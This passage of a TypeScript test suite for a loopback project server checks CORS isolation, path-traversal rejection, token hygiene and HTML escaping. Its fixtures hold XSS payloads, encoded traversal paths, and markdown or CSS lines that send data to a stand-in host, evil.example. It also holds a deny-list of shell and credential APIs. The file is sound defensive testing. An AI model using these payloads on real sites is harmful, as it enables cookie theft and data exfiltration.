		expect(previewRes.body).toContain("&lt;b&gt;bold&lt;/b&gt;");
		// CORS denial from the main origin: the preview listener never
		// echoes any origin, so main-origin pages get no read access.
		expect(previewRes.headers["access-control-allow-origin"]).toBeUndefined();

		async function previewRaw(
			method: string,
			path: string,
			headers: Record<string, string> = {},
		): Promise<RawResponse> {
			return new Promise((resolve, reject) => {
				const req = httpRequest({ host: "127.0.0.1", port: previewPort, method, path, headers }, (res) => {
					const chunks: Buffer[] = [];
					res.on("data", (chunk) => chunks.push(chunk as Buffer));
					res.on("end", () =>
						resolve({
							status: res.statusCode ?? 0,
							headers: res.headers as Record<string, string | string[] | undefined>,
							body: Buffer.concat(chunks).toString("utf8"),
						}),
					);
				});
				req.on("error", reject);
				req.end();
			});
		}
		// No command routes, no handshake, no session: everything but the
		// preview document is 404/405 on this listener.
		const commandAttempt = await previewRaw("POST", `/api/projects/${handles.projectId}/commands`, {
			host: `127.0.0.1:${previewPort}`,
			origin: handles.server.previewOrigin,
			cookie: client.cookie,
			"x-csrf-token": client.csrfToken,
			"content-type": "application/json",
		});
		expect([404, 405]).toContain(commandAttempt.status);
		const handshakeAttempt = await previewRaw("POST", "/api/handshake", {
			host: `127.0.0.1:${previewPort}`,
			origin: handles.server.previewOrigin,
			"content-type": "application/json",
		});
		expect([404, 405]).toContain(handshakeAttempt.status);
		const preflight = await previewRaw("OPTIONS", `/preview?ref=${stored.sha256}`, {
			host: `127.0.0.1:${previewPort}`,
			origin: handles.server.origin,
			"access-control-request-method": "GET",
		});
		expect(preflight.headers["access-control-allow-origin"]).not.toBe(handles.server.origin);

		// The main app references previews there: the read projection
		// advertises the separate preview origin.
		const view = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/view`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(view.status).toBe(200);
		expect((JSON.parse(view.body) as { previewOrigin: string }).previewOrigin).toBe(handles.server.previewOrigin);
	});

	it("serves built workbench assets on an ephemeral loopback port and rejects traversal", async () => {
		const root = createTempRoot();
		const dbPath = join(root, "runtime.sqlite");
		await seedProject(dbPath, "asset-probe");
		const assetDir = join(root, "wb-dist");
		const { mkdirSync, writeFileSync } = await import("node:fs");
		mkdirSync(assetDir, { recursive: true });
		writeFileSync(join(assetDir, "index.js"), "console.log('workbench probe');\n");
		const logLines: string[] = [];
		const server = await createProjectServer({
			databasePath: dbPath,
			actor: "server-test-owner",
			artifactDir: join(root, "artifacts"),
			workbenchDir: assetDir,
			onLog: (line) => {
				logLines.push(line);
			},
		});
		servers.push(server);
		const handles: ServerHandles = {
			server,
			dbPath,
			artifactDir: join(root, "artifacts"),
			projectId: "asset-probe",
			logLines,
		};
		// Ephemeral loopback bind, same as the serve path uses.
		expect(["127.0.0.1", "::1", "::ffff:127.0.0.1"]).toContain(server.host);
		const ok = await rawRequest(handles, "GET", "/workbench/index.js", {
			headers: { host: server.hostPort },
		});
		expect(ok.status).toBe(200);
		expect(ok.body).toContain("workbench probe");
		for (const hostile of [
			"/workbench/../project-server.test.ts",
			"/workbench/..%2f..%2fruntime.sqlite",
			"/workbench/%2e%2e/%2e%2e/runtime.sqlite",
		]) {
			const res = await rawRequest(handles, "GET", hostile, { headers: { host: server.hostPort } });
			expect([400, 404]).toContain(res.status);
		}
		const missing = await rawRequest(handles, "GET", "/workbench/does-not-exist.js", {
			headers: { host: server.hostPort },
		});
		expect(missing.status).toBe(404);
	});

	it("escapes REAL attack strings rendered through log/preview/artifact surfaces", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const attacks = [
			"<script>alert(1)</script>",
			"<img src=x onerror=alert(1)>",
			"<svg onload=alert(1)>",
			"[exfil](javascript:alert(document.cookie))",
			"![steal](https://evil.example/collect?c=data)",
			"[def]: //evil.example/exfil",
			'<iframe src="https://evil.example"></iframe>',
			"<!-- --> <style>@import url(https://evil.example/x.css)</style>",
		];
		const store = new ArtifactStore(handles.artifactDir);
		const stored = store.putText(`${attacks.join("\n")}\n`, "text/plain; charset=utf-8");

		const preview = await rawRequest(
			handles,
			"GET",
			`/api/projects/${handles.projectId}/preview?ref=${stored.sha256}`,
			{ headers: { host: client.host }, cookie: client.cookie },
		);
		expect(preview.status).toBe(200);
		expect(String(preview.headers["content-type"] ?? "")).toMatch(/text\/html/);
		// No raw executable markup survives rendering: every attack string is escaped text.
		expect(preview.body).not.toContain("<script>");
		expect(preview.body).not.toContain("<img ");
		expect(preview.body).not.toContain("<svg");
		expect(preview.body).not.toContain("<iframe");
		expect(preview.body).not.toContain("<style>");
		// Attribute text (onerror=/onload=) survives only as inert escaped
		// text inside <pre> — no tag opens, so nothing binds. Prove it:
		expect(preview.body).toContain("&lt;img src=x onerror=alert(1)&gt;");
		expect(preview.body).toContain("&lt;svg onload=alert(1)&gt;");
		// ("javascript:" as inert pre-escaped text is harmless; what must
		// never appear is executable markup — asserted above. It stays visible
		// as text so reviewers see exactly what was submitted.)
		// The escaped text is still present (nothing silently dropped).
		expect(preview.body).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
		expect(preview.body).toContain(
			"[exfil](javascript:alert(document.cookie))".replace(/&/g, "&amp;").replace(/</g, "&lt;"),
		);

		// Artifact reads stay inert text: never an executable content type.
		const artifact = await rawRequest(
			handles,
			"GET",
			`/api/projects/${handles.projectId}/artifacts/${stored.sha256}`,
			{ headers: { host: client.host }, cookie: client.cookie },
		);
		expect(artifact.status).toBe(200);
		expect(String(artifact.headers["content-type"] ?? "")).toMatch(/text\/plain/);
		expect(String(artifact.headers["content-security-policy"] ?? "")).toMatch(/sandbox/);
	});

	it("keeps tokens out of URLs, logs, referrers, and exported artifacts", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-leak-probe",
			expectedRevision: 4,
			kind: "run",
			input: { milestoneId: "m-run" },
		});
		const store = new ArtifactStore(handles.artifactDir);
		const stored = store.putText("exported artifact body\n", "text/plain; charset=utf-8");
		const artifact = await rawRequest(
			handles,
			"GET",
			`/api/projects/${handles.projectId}/artifacts/${stored.sha256}`,
			{ headers: { host: client.host }, cookie: client.cookie },
		);
		expect(artifact.status).toBe(200);
		const secrets = [handles.server.handshakeCode, client.csrfToken, client.cookie];
		for (const response of [artifact.body]) {
			for (const secret of secrets) {
				expect(response).not.toContain(secret);
			}
		}
		for (const line of handles.logLines) {
			for (const secret of secrets) {
				expect(line).not.toContain(secret);
			}
		}
		const view = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/view`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(String(view.headers["referrer-policy"] ?? "")).toMatch(/no-referrer/);
	});
});

describe("project loopback server: forbidden surfaces stay absent (10.5)", () => {
	const serverDir = fileURLToPath(new URL("../src/project-server", import.meta.url));

	function sourceFilesUnder(root: string): string[] {
		const files: string[] = [];
		for (const entry of readdirSync(root)) {
			const path = join(root, entry);
			if (statSync(path).isDirectory()) files.push(...sourceFilesUnder(path));
			else if (path.endsWith(".ts")) files.push(path);
		}
		return files;
	}

	it("exposes no publication/delivery controls and no raw SQL, shell, or provider-token surfaces", () => {
		// The standard CORS response header access-control-allow-credentials
		// is required for cookie auth and is not a provider-token surface.
		const sources = sourceFilesUnder(serverDir).map((path) =>
			readFileSync(path, "utf8")
				.toLowerCase()
				.replace(/access-control-allow-credentials/g, ""),
		);
		expect(sources.length).toBeGreaterThan(0);
		for (const source of sources) {
			expect(source).not.toMatch(/publish/);
			expect(source).not.toMatch(/deliver/);
			expect(source).not.toMatch(/child_process/);
			expect(source).not.toMatch(/execsync|execfile|spawnSync/);
			expect(source).not.toMatch(/credential|apikey|api_key|password/);
			expect(source).not.toMatch(/select\s+.*\s+from\s+|insert\s+into\s+|delete\s+from\s+/);
		}
	});

	it("rejects publication-shaped command kinds at the allowlist boundary", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		for (const kind of ["publish", "deliver", "deploy", "sql", "shell"]) {
			const res = await authedCommand(handles, client, handles.projectId, {
				commandId: `cmd-forbidden-${kind}`,
				expectedRevision: 3,
				kind,
				input: {},
			});
			expect(res.status).toBe(400);
		}
	});
});
